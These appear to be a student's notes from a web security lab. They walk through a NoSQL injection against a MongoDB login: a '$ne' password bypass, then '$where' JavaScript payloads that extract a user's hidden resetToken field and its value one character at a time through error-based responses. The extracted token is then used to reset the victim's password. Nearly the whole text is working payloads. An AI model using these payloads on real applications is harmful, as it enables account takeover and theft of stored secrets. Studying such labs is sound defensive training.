
let userInfo = {
	"_id": "LONG_NUMBER"
	"username":"carlos",
	"password":{
		"$ne":""
	},
	"$where": "function(){ if(Object.keys(this)[4].match('aaa')) return 1; else return 0;}"
}

db.user.findOne(userInfo);

// Where is trying to find which are the keys of userInfo 
// If True, application returns "Account Locked"
"$where": "function(){ if(Object.keys(this)[0].match('_id')) return 1; else return 0;}"
// If False, application returns "Invalid Username or Password"
"$where": "function(){ if(Object.keys(this)[4].match('aaa')) return 1; else return 0;}"
// If Index is out of range, it returns "Internal Server Error"
"$where": "function(){ if(Object.keys(this)[5].match('aaa')) return 1; else return 0;}"

// Use intruder to guess the length of the key
"$where": "function(){ if(Object.keys(this)[4].length == 1) return 1; else return 0;}"
// Length is 10

// Goal is to guess the name of the key
// Now guess if first character is "a" Example
"$where": "function(){ if(Object.keys(this)[4].match(/^a/)) return 1; else return 0;}"
// Use intruder to guess the first character, enter a list from a-z, A-Z and 0-9
// Key is "resetToken"

// Now guess they length of the key
"$where": "function(){ if(this.resetToken.length == 1) return 1; else return 0;}"
// Length is 16

"$where": "function(){ if(this.resetToken.match(/^a/)) return 1; else return 0;}"
e5b72899791d9d24

// Use endpoint tin browser to reset password for victim
/forgot-password?resetToken=e5b72899791d9d24